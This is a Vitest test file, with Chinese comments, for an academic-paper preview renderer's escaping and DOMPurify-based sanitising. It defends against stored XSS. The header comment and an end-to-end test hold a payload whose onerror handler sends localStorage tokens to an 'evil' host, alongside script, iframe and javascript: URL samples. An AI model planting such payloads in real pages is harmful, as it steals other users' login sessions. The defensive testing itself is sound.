/**
 * 论文预览的 HTML 渲染与安全（B4-10）。
 *
 * ## 为什么这组测试是「安全测试」而不只是「功能测试」
 *
 * 预览用 `v-html` 渲染正文，而正文是**用户输入**，项目又有共享可见性
 * （导师与同门能看到别人的稿子）—— 不过消毒就是**存储型 XSS**：
 * A 在自己的稿子里写一段 `<img src=x onerror="fetch('//evil/'+localStorage.token)">`，
 * B 打开预览就泄露登录态。
 *
 * 所以这里用真实的攻击载荷逐条验：`<script>`、`onerror`、`javascript:` URL、
 * `<iframe>` 都必须被剥掉，而**正常正文一个字不能少**。
 */
import { describe, expect, it } from "vitest";

import {
  escapeHtml,
  renderSectionHtml,
  sanitizeHtml,
  textToParagraphHtml,
} from "@/utils/paperRender";

describe("escapeHtml", () => {
  it("转义五个影响解析的字符", () => {
    expect(escapeHtml(`<a href="x">&'`)).toBe("&lt;a href=&quot;x&quot;&gt;&amp;&#39;");
  });

  it("& 先转，不会二次转义", () => {
    // 若先转 < 再转 &，"&lt;" 会被转成 "&amp;lt;"，页面上出现字面量 "&lt;"
    expect(escapeHtml("<")).toBe("&lt;");
  });

  it("空值安全", () => {
    expect(escapeHtml("")).toBe("");
  });
});

describe("textToParagraphHtml", () => {
  it("按空行分段，每段一个 <p>", () => {
    expect(textToParagraphHtml("第一段。\n\n第二段。")).toBe("<p>第一段。</p><p>第二段。</p>");
  });

  it("多个连续空行只算一次分段", () => {
    expect(textToParagraphHtml("甲。\n\n\n\n乙。")).toBe("<p>甲。</p><p>乙。</p>");
  });

  it("**段内单个换行转 <br>**（作者用 Shift+Enter 写的软换行）", () => {
    expect(textToParagraphHtml("第一行\n第二行")).toBe("<p>第一行<br />第二行</p>");
  });

  it("空内容 → 空串（不产生空的 <p>）", () => {
    expect(textToParagraphHtml("")).toBe("");
    expect(textToParagraphHtml("   \n\n  ")).toBe("");
  });

  it("**正文里的 HTML 被转义**（这是第一道防线）", () => {
    const html = textToParagraphHtml('<script>alert(1)</script>');
    expect(html).not.toContain("<script>");
    expect(html).toContain("&lt;script&gt;");
  });

  it("perLine：参考文献逐行一条，空行跳过", () => {
    const html = textToParagraphHtml("[1] 甲. 题名[J]. 2024.\n\n[2] 乙. 题名[J]. 2023.", {
      perLine: true,
    });
    expect(html).toBe("<p>[1] 甲. 题名[J]. 2024.</p><p>[2] 乙. 题名[J]. 2023.</p>");
  });

  it("perLine：不按空行分段（否则整串参考文献变一个大段落）", () => {
    const html = textToParagraphHtml("甲\n乙\n丙", { perLine: true });
    expect(html.split("</p>").filter((s) => s !== "")).toHaveLength(3);
  });
});

describe("sanitizeHtml（安全红线）", () => {
  it("剥掉 <script>", () => {
    const out = sanitizeHtml("<p>正文</p><script>alert(1)</script>");
    expect(out).not.toContain("script");
    expect(out).toContain("正文");
  });

  it("剥掉 onerror 之类的内联事件", () => {
    const out = sanitizeHtml('<img src=x onerror="alert(1)">');
    expect(out).not.toContain("onerror");
  });

  it("剥掉 <iframe>（可用来钓鱼）", () => {
    const out = sanitizeHtml('<iframe src="//evil"></iframe><p>正文</p>');
    expect(out).not.toContain("iframe");
    expect(out).toContain("正文");
  });

  it("剥掉 javascript: 链接", () => {
    const out = sanitizeHtml('<a href="javascript:alert(1)">点我</a>');
    expect(out).not.toContain("javascript:");
  });

  it("**剥掉 style 与 class**（前者能盖住界面，后者会撞项目自己的类名）", () => {
    const out = sanitizeHtml('<p style="position:fixed;inset:0" class="paper-split__x">正文</p>');
    expect(out).not.toContain("style");
    expect(out).not.toContain("class");
    expect(out).toContain("正文");
  });

  it("保留正常格式标签（粗体/斜体/上下标/列表）", () => {
    const out = sanitizeHtml("<p><strong>粗</strong><em>斜</em><sub>下</sub><sup>上</sup></p>");
    for (const tag of ["strong", "em", "sub", "sup"]) {
      expect(out).toContain(tag);
    }
  });

  it("保留表格与 colspan", () => {
    const out = sanitizeHtml('<table><tr><th colspan="2">表头</th></tr></table>');
    expect(out).toContain("table");
    expect(out).toContain("colspan");
  });

  it("空输入 → 空串", () => {
    expect(sanitizeHtml("")).toBe("");
  });
});

describe("renderSectionHtml（组合）", () => {
  it("纯文本走转义 + 分段 + 消毒", () => {
    const html = renderSectionHtml("第一段。\n\n第二段含 <b>标签</b>。");
    expect(html).toContain("<p>第一段。</p>");
    // 用户写的 "<b>" 被转义成文本，而不是被当成粗体
    expect(html).toContain("&lt;b&gt;");
  });

  it("treatAsHtml 时直接消毒（B4-11 富文本路径）", () => {
    const html = renderSectionHtml("<p><strong>粗</strong></p><script>x</script>", {
      treatAsHtml: true,
    });
    expect(html).toContain("strong");
    expect(html).not.toContain("script");
  });

  it("**攻击载荷端到端被清掉**（这是本文件存在的理由）", () => {
    const payload = `<img src=x onerror="fetch('//evil/'+localStorage.scia_access_token)">正文`;
    const html = renderSectionHtml(payload);

    /* ⚠️ 断言的是「没有可执行的标签」，不是「没有 onerror 这个词」。

       正文走的是**转义**路径，所以这段载荷会变成页面上**可见的文本**：
       `&lt;img src=x onerror="..."&gt;正文`。用户看到自己写的原文，浏览器
       不会解析它 —— 这是正确行为，也正是「转义」与「剥标签」的区别：

       - 转义：把 `<` 变成 `&lt;`，内容原样显示，**用户看得见自己写了什么**；
       - 剥标签：把标签整段删掉，用户写的字会凭空少一块。

       对纯文本正文用转义是对的（作者本来就想要这些字符）。
       断言写成 `not.toContain("onerror")` 会误判 —— 那条只有「剥标签」路径才成立。 */
    expect(html).not.toContain("<img");
    expect(html).not.toContain("<script");
    // 载荷作为文本存在（用户可见），但已不可能执行
    expect(html).toContain("&lt;img");
    expect(html).toContain("正文");
  });

  it("富文本路径下攻击载荷的**属性**被剥掉（img 本身现在合法了）", () => {
    /* `treatAsHtml` 是 B4-11 之后的路径：正文本身是 HTML，**不能转义**
       （否则所有格式都变成字面量），只能靠 DOMPurify 剥。

       ## 这条断言在 B4-16a 改过，改的理由
       原来断言的是「`<img>` 整条消失」，因为那时 `img` 不在白名单里。
       B4-16a 要插图，`img` 进了白名单 —— 于是 `img` 保留是**预期行为**。
       所以判据改成「属性必须真的消失」：`onerror` 不能留、`src` 不能是
       可执行或外链的形态。**安全红线没放宽，只是被断言的对象变了。** */
    const payload = `<p>正文</p><img src=x onerror="alert(1)">`;
    const html = renderSectionHtml(payload, { treatAsHtml: true });
    expect(html).not.toContain("onerror");
    expect(html).toContain("正文");
    // 更狠的两条：可执行 URI 与外链一律剥掉（见 figureCaption.spec.ts 的同类断言）
    const danger = renderSectionHtml('<p><img src="javascript:alert(1)"></p>', {
      treatAsHtml: true,
    });
    expect(danger.toLowerCase()).not.toContain("javascript:");
    const remote = renderSectionHtml('<p><img src="https://x.example/p.png"></p>', {
      treatAsHtml: true,
    });
    expect(remote).not.toContain("x.example");
  });

  it("空内容 → 空串", () => {
    expect(renderSectionHtml("")).toBe("");
    expect(renderSectionHtml("  ")).toBe("");
  });
});
